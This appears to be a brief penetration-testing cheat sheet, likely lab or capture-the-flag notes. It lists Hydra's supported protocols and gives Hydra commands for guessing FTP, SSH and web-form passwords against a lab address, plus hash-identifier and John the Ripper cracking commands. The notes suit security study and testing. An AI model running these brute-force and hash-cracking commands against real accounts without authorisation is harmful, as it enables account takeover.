# Hydra
protocols: Asterisk, AFP, Cisco AAA, Cisco auth, Cisco enable, CVS, Firebird, FTP,  HTTP-FORM-GET, HTTP-FORM-POST, HTTP-GET, HTTP-HEAD, HTTP-POST, HTTP-PROXY, HTTPS-FORM-GET, HTTPS-FORM-POST, HTTPS-GET, HTTPS-HEAD, HTTPS-POST, HTTP-Proxy, ICQ, IMAP, IRC, LDAP, MS-SQL, MYSQL, NCP, NNTP, Oracle Listener, Oracle SID, Oracle, PC-Anywhere, PCNFS, POP3, POSTGRES, RDP, Rexec, Rlogin, Rsh, RTSP, SAP/R3, SIP, SMB, SMTP, SMTP Enum, SNMP v1+v2+v3, SOCKS5, SSH (v1 and v2), SSHKEY, Subversion, Teamspeak (TS2), Telnet, VMware-Auth, VNC and XMPP.
    export MACHINE_IP=10.10.10.10
    hydra -l user -P passlist.txt ftp://$MACHINE_IP
    hydra -l <username> -P <full path to pass> $MACHINE_IP -t 4 ssh

## Post Web Form
    hydra -l <username> -P <wordlist> $MACHINE_IP http-post-form "/base_url:username=^USER^&password=^PASS^:F=incorrect" -V
    hydra -L <usernamelist> -P <wordlist> $MACHINE_IP http-post-form "/base_url:username=^USER^&password=^PASS^:F=incorrect" -V

# identify hash
   hash-identifier

## John the ripper
     john --wordlist=/path_to_wordlist hash.txt

## hash cat
